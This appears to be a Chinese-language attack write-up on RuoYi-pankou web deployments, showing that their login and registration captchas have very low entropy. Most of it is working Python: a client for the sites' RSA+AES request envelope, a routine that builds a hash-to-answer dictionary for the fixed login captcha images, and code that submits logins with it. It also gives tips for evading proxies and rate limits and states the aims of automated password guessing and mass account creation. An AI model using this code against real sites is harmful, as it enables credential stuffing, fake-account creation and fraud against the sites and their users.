# RuoYi-pankou 图形验证码熵极低：登录码=固定图片池，注册码取值池≈16

适用：RuoYi-pankou 系（/ruoyi-pankou 前缀、RSA+AES 信封、/login/getValidCode + /login/getRegisterCode + /login/validLogin + /login/register）。
结论（在一个实例上实测，同族站应逐个复测）：验证码校验真实存在、严格绑 SESSION，但**信息熵不足**——
登录码是服务端固定图片池（同字节同值），注册码取值池只有十余个值。

---

## 0. 信封与公共件

```python
import base64, os, json, time, hashlib
import requests, urllib3
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5, AES
from Crypto.Util.Padding import pad, unpad
urllib3.disable_warnings()

BASE = "https://<HOST>"
API  = BASE + "/ruoyi-pankou"
REF  = BASE + "/register?code=<邀请码>"

def get_pub():
    s = requests.Session(); s.trust_env = False
    r = s.get(API + "/login/public-key", verify=False, timeout=20)
    return r.json()["publicKey"]          # 多数实例直接回明文 PEM

KEY = RSA.importKey(get_pub())

def enc(plain: str):
    fp = base64.b64encode(os.urandom(16)).decode()
    dp = base64.b64encode(os.urandom(16)).decode()
    k, iv = base64.b64decode(fp), base64.b64decode(dp)
    data = base64.b64encode(AES.new(k, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))).decode()
    ek   = base64.b64encode(PKCS1_v1_5.new(KEY).encrypt(fp.encode())).decode()
    return {"encryptedKey": ek, "encryptedData": data, "iv": dp}, k, iv

def dec(js, k, iv):
    raw = js.get("encryptedResp") if isinstance(js, dict) else None
    if not raw:
        return js
    pt = AES.new(k, AES.MODE_CBC, iv).decrypt(base64.b64decode(raw))
    try: pt = unpad(pt, 16)
    except Exception: pt = pt.rstrip(b"\x00")
    return json.loads(pt.decode("utf-8", "replace"))

def post(s, path, obj):
    body, k, iv = enc(json.dumps(obj, ensure_ascii=False, separators=(",", ":")))
    h = {"Content-Type": "application/json",
         "Accept": "application/json, text/plain, */*",
         "Origin": BASE, "Referer": REF,
         "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"}
    r = s.post(API + path, json=body, headers=h, verify=False, timeout=25)
    try: return r, dec(r.json(), k, iv)
    except Exception: return r, None

def new_session():
    s = requests.Session(); s.trust_env = False; s.verify = False
    return s
```

取码并拿原始 JPEG 字节（**hash 一定要算原始字节**）：

```python
def fetch_code(s, path, payload):
    r, d = post(s, path, payload)
    uri = ((d or {}).get("data") or {}).get("codeimg", "")
    if not uri: return None, r, d
    raw = base64.b64decode(uri.split(",", 1)[1])       # 原始 JPEG
    return raw, r, d

# 登录码：payload 传加密的空串/空对象
raw, r, d = fetch_code(new_session(), "/login/getValidCode", "")
sha = hashlib.sha256(raw).hexdigest()
print(sha, r.headers.get("Set-Cookie"), r.headers.get("cf-cache-status"))
```

---

## 1. 登录码 = 服务端固定图片池（核心判据）

采样方式：**每次请求都新建 Session**，间隔 ≥5s，重复 20 次。

实测结果（20 次取样）：

| 观测 | 值 |
|---|---|
| 不同 sha256 数 | 11 / 20 |
| 重复出现的 hash | c696e3f3×3、7007243f×3、2cc55112×2、d56e2a72×2、62e9b8ae×2、7addc88e×2、0a081724×2 |
| 重复图片像素 | MAD = 0（逐字节相同） |
| 响应头 | 每次都是新的 `Set-Cookie: SESSION=…`；`cf-cache-status: DYNAMIC` |

判据链（三条同时成立才叫"固定池"，缺一条都不能下结论）：
1. 不同 hash 数显著少于样本数，且重复是**完全相同的字节**（不是相似图）；
2. 每次请求都被下发新 SESSION ⇒ 不是会话级缓存；
3. 响应头显示动态回源（本环境 cf-cache-status: DYNAMIC）⇒ 不是 CDN 缓存重放。

补充反证：同一张图在一个"从未请求过验证码"的全新 session 里出现时，用该图对应的文本提交登录照样通过
（例：sha d56e2a72be03 → OCR 2bd6 → `POST /login/validLogin` 返回 `{"code":"200","msg":"处理成功","success":true,"data":{"token":"eyJ…"}}`；
另一图 8974dff23913 → 4tuv 同样成功）。这说明是**服务端图片池 + 校验时只查图片对应的值**，与会话无关。

建字典与使用：

```python
# 1) 采样阶段：累积 (sha256 -> 图片字节)
pool = {}
for _ in range(20):
    raw, _, _ = fetch_code(new_session(), "/login/getValidCode", "")
    pool[hashlib.sha256(raw).hexdigest()] = raw
    time.sleep(5.2)

# 2) 一次性 OCR（阈值投票，见 kb ruoyi-pankou-register-captcha-ocr-mass-account 第 6.1 节）
hash2text = {h: ocr_vote(b) for h, b in pool.items()}
# 建议每张图 OCR 2~3 次比对，人工抽检 3~5 张，确认区分大小写

# 3) 使用：取本次的图 → 查字典 → 同 session 立即提交
s = new_session()
raw, _, _ = fetch_code(s, "/login/getValidCode", "")
yzm = hash2text.get(hashlib.sha256(raw).hexdigest())
if yzm:
    r, d = post(s, "/login/validLogin", {"userid": UID, "pwd": PWD, "yzm": yzm})
    print(d)   # 期望 {"code":"200","msg":"处理成功","success":true,"data":{"token":...}}
```

注意：不要"盲试历史值"——该 session 必须拿到**同一张图**，值才有效（池里不同图的码不同）。

---

## 2. 注册码 = 新渲染但取值池极小（熵≈4bit）

`/login/getRegisterCode`（加密体 `{"token":""}`）每次返回的图 sha256 都不同（真·每次新渲染），
但**取值范围**很小。70 个全新 session 采样，OCR 后只得到 27 个标签：

```
stuv ×7  2bd6 ×6  t8vw ×5  tuvw ×5  ab1d ×5  ...
```

用注册接口本身做真值 oracle（同 session，取码后立刻提交）：

| 提交内容 | 回显 | 含义 |
|---|---|---|
| 本 session 图的正确值（如 9t2v / abd6 / stuv） | `{"code":"200","msg":"处理成功"}` + 唯一性校验 → 「用户已经存在！」 | 过码，真写库 |
| OCR 错读 | `{"code":"400","msg":"注册失败，验证码错误！"}` | 码错但仍在本会话 |
| 未取码 / 换 session 的旧值 | `{"code":"400","msg":"注册失败，验证码失效！"}` | 会话绑定 |

真值侧也观察到重复（stuv、abd6、9t2v 多轮出现），粗估真值池 ≈16 个 ⇒ 熵 ≈ log2(16) = 4 bit。
实际利用不必穷举 16 个：OCR 一次 + 少量候选兜底（同 session 取新码再试，不要用错码反复打同一个码位）即可稳定建号。

---

## 3. 阴性对照（必须做，定口径用）

| 实验 | 结果 |
|---|---|
| 未取码 session 直接提交 8 个固定候选 | 8/8 「注册失败，验证码失效！」 |
| 已验证真值 stuv / abd6 换新 session 重放 | 2/2 「注册失败，验证码失效！」 |
| 同 session 先提交错码再提交正确码 | 「验证码失效！」（失败即销毁） |

=> **没有静态默认码，也不支持跨会话复用**。正确的结论表述是：
"登录码为服务端固定图片池（同字节同值，可用哈希字典 100% 通过）；注册码取值池约 16 个（熵≈4bit）；
两者都严格绑 SESSION"。不要写成"万能验证码"。

---

## 4. 失败时的常见原因

- 全 200 但 body 是 HTML/空 → 打到了代理页：`trust_env=False` / `curl --noproxy '*'`，必要时 `--resolve` 直连源站。
- 解密失败 → key/iv 用了上一次的 fp/dp（每次请求必须新生成）。
- "hash 每次都不同，所以不是固定池" → 大概率对解密后的 JSON 或重编码 PNG 取 hash 了；必须取 `codeimg` 去掉 `data:image/jpeg;base64,` 后的原始字节。
- 拿对了图但登录仍报验证码错 → 取码与提交不是同一个 Session（SESSION cookie 丢失/被新请求覆盖）。
- 采样太密被限速/风控 → 单线程 ≥5s/请求；本实例 60 次取码无 429，但不保证所有同族站。

---

## 5. 影响与后续

这条本身不给账号权限，但把登录/注册侧的反自动化成本降到接近零：
- 登录侧：可无限自动过码地做口令尝试（是否被"同码 4 次窗口"与其他锁定策略限制需另测）；
- 注册侧：配合"同码可重复注册"与"注册字段无白名单"，可批量铸真实会员号做后续越权/资金面测试。

相关条目：
- `ruoyi-pankou-register-captcha-ocr-mass-account`（注册码 OCR 批量建号 + 信封客户端全文）
- `ruoyi-pankou-register-captcha-replay-no-onetime-no-ratelimit`（一码同会话连铸）
- `ruoyi-pankou-register-mass-assignment-vip-field-override`（注册字段无白名单）
- `b.cc-ruoyi-pankou-锁定绕过-验证码复用做在线撞库-约-3000-次全负-onepiece-admin`（登录撞库负面结论）